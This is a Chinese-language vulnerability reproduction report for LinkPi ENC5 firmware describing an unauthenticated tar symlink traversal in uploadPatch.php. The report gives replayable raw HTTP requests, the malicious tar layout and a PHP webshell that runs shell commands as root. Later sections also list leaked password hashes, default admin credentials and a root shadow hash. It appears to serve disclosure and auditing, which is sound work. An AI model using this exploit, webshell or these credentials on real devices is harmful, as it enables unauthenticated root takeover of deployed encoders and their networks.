# VULN-uploadpatch-tar-symlink-rce —— LinkPi ENC5 20260930 `/link/upd/uploadPatch.php` 未认证 tar 符号链接穿越任意文件写（写 webroot 得 root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（`/link/webflex/link/upd/uploadPatch.php`，未 include `session.php`）
- 漏洞组件：`/link/webflex/link/upd/uploadPatch.php`（无 `session.php`、无任何认证）
- 根因：
  - 处理器把分片上传写成 `/link/update/update.tar`，md5 自洽校验（`fileMd5` 由客户端提交）后执行
    `tar xf '/link/update/update.tar' link/config/hardware.json allow.json -C /tmp/ 2>/dev/null`
    （`uploadPatch.php` 第 100 行，vendor BusyBox v1.20.2 tar）。
  - 代码以为只按成员名提取两个文件，但 BusyBox tar 允许归档里的 `allow.json` 是**符号链接**；
    随后的成员 `allow.json/<probe>.php` 会沿该符号链接写出 `/tmp`。把 `allow.json` 指向
    `/link/webflex`，即把任意 PHP 文件写进 nginx webroot（php-fpm 以 `-R` root 运行）。
  - 末尾的机型/版本校验也被绕过：`/tmp/allow.json` 实际是目录，`file_get_contents()` 返回
    false，`json_decode()` 为 null，`(int)null = 0` 不大于当前版本，校验通过并返回
    `{"success":true,"upload":"0",...}`。
- 触发：未认证 multipart `POST /link/upd/uploadPatch.php`，字段
  `chunkCount=1&chunkIndex=0&chunkSize=<n>&fileSize=<n>&fileMd5=<md5>`、
  `fileBlob=@update.tar`；tar 内容：
  `allow.json`（symlink → `/link/webflex`）+ `allow.json/<probe>.php`（webshell）。
- 可观察现象：
  - 对照 1：未认证 `GET /dashboard.php` → 302 `/login.php`（`session.php` 门存在）
  - 对照 2：触发前 `GET /<probe>.php` → **404**
  - 触发：上传返回 `{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"..."}`
  - 读回：`GET /<probe>.php?c=id` → **200**，
    `UPPATCH_RV-15584f7ee6250b83d46ba7ad_71d32144|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`
- 证据：`evidence/VULN-uploadpatch-tar-symlink-rce.pcap`（50 帧）、
  `poc/VULN-uploadpatch-tar-symlink-rce.py`、本报告
- 估计严重度：CWE-59（符号链接跟随）/ CWE-434 → root 代码执行，CVSS 3.1
  `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8**

## 2. 前置条件与边界

- 需要的配置：无。`/link/update` 存在（0777），`/link/webflex` 可写，php-fpm 为 root，vendor
  BusyBox tar 1.20.2 随 rootfs 提供。
- 触发条件：访问 Web 端口 80；`uploadPatch.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不依赖会话、不依赖 `$_FILES` 的文件名扩展名（tar 为 `update.tar`，扩展名白名单只在前端 JS）。
- 不依赖设备重启。另有一条“按设计”的升级链：上传任意 `update.tar` 后重启，`/link/shell/update.sh`
  会 `tar -xof /link/update/update.tar -C /` 且不验签（本轮已确认源码，未在容器内实测重启链，
  因为容器不跑 vendor `init.sh`；本 PoC 走的是 uploadPatch 自身提取步骤，无需重启）。
- 与已交付条目的关系：与 `VULN-uploadres-traversal-rce`（`uploadRes.php` 的 `fileName` 路径穿越）
  和 `VULN-uploadconf-tzselect-rce`（`uploadConf.php` 的 zip + `tzselect`）是**不同端点、不同根因**；
  与 `VULN-relay-saveconfigfile-filewrite-rce` 同样不同端点。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）、BusyBox 1.20.2
- 源码要点：
  - `link/upd/uploadPatch.php` 第 40 行 `$finalFile = "/link/update/update.tar";`
  - 第 100 行 `exec("tar xf " . escapeshellarg($finalFile) . " link/config/hardware.json allow.json -C /tmp/ 2>/dev/null", ...)`
  - 第 103–126 行：读 `/tmp/link/config/hardware.json` 比较 `fac`；读 `/tmp/allow.json` 比较版本
  - BusyBox tar 实测：归档内 `allow.json` 为 symlink 时，`allow.json/<file>` 成员经符号链接写穿

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 <image>
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadpatch-tar-symlink-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadpatch-tar-symlink-rce \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 每次运行使用随机文件名（`up_<8hex>.php`），4 个请求均带 `X-Repro-Nonce`：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 2 | `GET /up_492fa8bc.php` | 404（对照） |
| 3 | `POST /link/upd/uploadPatch.php`（multipart，tar 含 symlink） | 200 `{"success":true,"upload":"0",...}` |
| 4 | `GET /up_492fa8bc.php?c=id` | 200 `UPPATCH_<nonce>_71d32144\|REMOTE=192.168.65.1\|uid=0(root) ...` |

上传的 tar（PoC 内用 Python `tarfile` USTAR 生成）：

| 成员 | 类型 | 内容 |
|---|---|---|
| `allow.json` | symlink | → `/link/webflex` |
| `allow.json/up_492fa8bc.php` | 普通文件 | `<?php echo "UPPATCH_<nonce>_71d32144\|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "\|"; system($_GET["c"] ?? "id"); ?>` |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-15584f7ee6250b83d46ba7ad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=34a9dc61397a9f2a02648f0cac405b83; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /up_<hex>.php` → 404

```http
GET /up_492fa8bc.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-15584f7ee6250b83d46ba7ad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadPatch.php`（multipart，tar 里有 symlink `allow.json -> /link/webflex` + 目录成员 `allow.json/up_<hex>.php`）

```http
POST /link/upd/uploadPatch.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 10979
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulnba26cfd1a57f4beba7e2150be162065b
X-Repro-Nonce: RV-15584f7ee6250b83d46ba7ad
Connection: close

<body 构造（multipart/form-data，共 10 979 字节；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="chunkCount"

1
------vuln<bnd>
Content-Disposition: form-data; name="chunkIndex"

0
------vuln<bnd>
Content-Disposition: form-data; name="chunkSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileSize"

<tar 字节数>
------vuln<bnd>
Content-Disposition: form-data; name="fileMd5"

<md5(tar)>
------vuln<bnd>
Content-Disposition: form-data; name="fileBlob"; filename="update.tar"
Content-Type: application/octet-stream

<update.tar：make_tar() 生成的 USTAR：
   成员 1  allow.json                 type=SYMLINK, linkname=/link/webflex, mode 0777
   成员 2  allow.json/up_<hex>.php    mode 0644，内容为 PHP
          <?php echo "<marker>|REMOTE=" . $_SERVER["REMOTE_ADDR"] . "|";
                 system($_GET["c"] ?? "id"); ?> >
------vuln<bnd>--
（完整原始 body 见抓包；tar 由 poc 的 make_tar() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"eb7a4ba68dd8c735712a31be6cd8f3c4"}
```

### 第 4 步：读回：`GET /up_<hex>.php?c=id` → 200 `UPPATCH_<nonce>_<hex>|REMOTE=...|uid=0(root)`

```http
GET /up_492fa8bc.php?c=id HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-15584f7ee6250b83d46ba7ad
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

UPPATCH_RV-15584f7ee6250b83d46ba7ad_492fa8bc|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-uploadpatch-tar-symlink-rce.pcap`
- 帧数：**50**；sha256：`a60eaf1e5f108c91aed52d180b7815e941b011aaac1e6239fc12fae77e945b69`
- 本次运行 nonce：`RV-15584f7ee6250b83d46ba7ad`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **6** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57352`（宿主发布端口）；时间窗 2026-12-20T02:14:47Z – 2026-12-20T02:14:47Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：4 个 HTTP 请求、4 个 HTTP 响应）：
  - 帧 5 `GET /dashboard.php` → 帧 7 (**302**)
  - 帧 17 `GET /up_492fa8bc.php` → 帧 19 (**404**)
  - 帧 31 `POST /link/upd/uploadPatch.php` → 帧 33 (**200**)
  - 帧 43 `GET /up_492fa8bc.php?c=id` → 帧 45 (**200**)

### 5.2 关键响应（本次抓包）

- 帧 7（stream 0）→ HTTP **302**（空 body）
- 帧 19（stream 1）→ HTTP **404**，body: `File not found.`
- 帧 33（stream 2）→ HTTP **200**，body: `{"success":true,"done":true,"upload":"0","file":"\/link\/update\/update.tar","md5":"eb7a4ba68dd8c735712a31be6cd8f3c4"}`
- 帧 45（stream 3）→ HTTP **200**，body: `UPPATCH_RV-15584f7ee6250b83d46ba7ad_492fa8bc|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS GET /up_492fa8bc.php?c=id -> 'UPPATCH_RV-15584f7ee6250b83d46ba7ad_492fa8bc|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(ro'; client 192.168.65.1`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 对照 2 | 触发前 `GET /up_*.php` | 404 | 404 |
| 触发 | 未认证 multipart 上传 symlink tar | 200 `success=true` | 200 `{"success":true,...}` |
| 读回 | `GET /up_*.php?c=id` | 200 含 nonce 标记 + root id + 非回环来源 | 200 全部命中 |

## 7. 本轮其他已测候选（未出条目，如实记录）

- `Link\Api\*` 逐一评估（`monitor.php` 派发器，已交付 `VULN-monitor-api-auth-bypass-rce`）：
  除 `System::set_ntpd`（已交付）与 `System::set_sys_date`（同一派发器内的第二个注入点，
  已在该报告 docstring 记录）外，`disk/encoder/layout/ndi/output/overlay/record/stream` 的
  文件/命令调用参数都不是请求可控的任意路径或命令；`User::lph_login` 用原始 md5 哈希当
  口令（`passwd != stored_md5`）且 `link_verify(false)` 可跳过，配合未认证可读的
  `/config/passwd.json` 可换到 L/P/H-HASH 会话，但它与已交付的 `monitor.php` 免鉴权派发器
  同源，且通过 `/link/<Class>/<func>` 还需 `verify=true` 的 Digest（verify.php 硬编码
  admin:admin，属已交付默认口令范畴），不单独出条目。
- `Local::checkLocalhost()` 用 `REMOTE_ADDR` 判 127.0.0.1/::1，经发布端口访问无法满足；
  未发现经 nginx 伪造的途径（无 `X-Forwarded-For` 读取）。
- 登录/会话：`login.php`/`action.php` 的账号比对为 `md5($passwd)`，无 `0e` 魔术哈希；
  `superadmin` 哈希 `8136684ebace0b40094d37aecf66269f` 用 23.6 万词字典 + 常见变体与
  linkpi/enc1 组合未命中；`session.php` 仅按 `$_SESSION['login']` in_array 判断；登出仅清除；
  PHP session 设置未在 php.ini 覆盖（默认 `session.save_path`），未发现可预测/固定会话。
- `.htaccess` 改写：源码中 `file_put_contents` 写 `.htaccess` 只有 `root/setLphAuth`（经
  `relay.php`，已记录），无其它未认证入口。
- 路径/文件泄露：`/config/` 目录列表 403，但文件可未认证直读（`passwd.json` 哈希、
  `config.json`、`netManager.json`、`push.json`、`rtmp.conf` 等默认值，未含有效凭据）；
  `/.htaccess`、`/.gitignore` 200；`/res/` `/usb/` `/files/` `/timezone/` `/alarm/` 为
  JSON autoindex；未发现 `.bak/.swp/.zip` 或源码泄露；`uploadStorage.php` 限制在 `/root/usb`
  且拒绝 `..`；未发现 PUT/OPTIONS 或 PATH_INFO/%00 绕过。
- nginx 附加端口：镜像内 nginx 还监听 1935（rtmp）、8888（rtmp stat/control）、8801/8802、
  88（反代 80）以及 `/RPC*` 反代到 127.0.0.1:6001+（容器内无后端监听），镜像仅 EXPOSE 80，
  `docker run -itdP` 下外部不可达，未计 PASS。
- `/etc/shadow` 含 root DES 哈希（`gddJ/I./SiYFM`），因容器未启动 telnet/ssh 且仅发布 80，
  无法按契约实测网络可达，仅记录为候选。

## 8. 参考

- 固件 `/link/webflex/link/upd/uploadPatch.php`、`/link/shell/update.sh`
  （20260930 rootfs 原始文件）
- `REPORT-VULN-uploadres-traversal-rce.md`（同目录不同端点/根因）
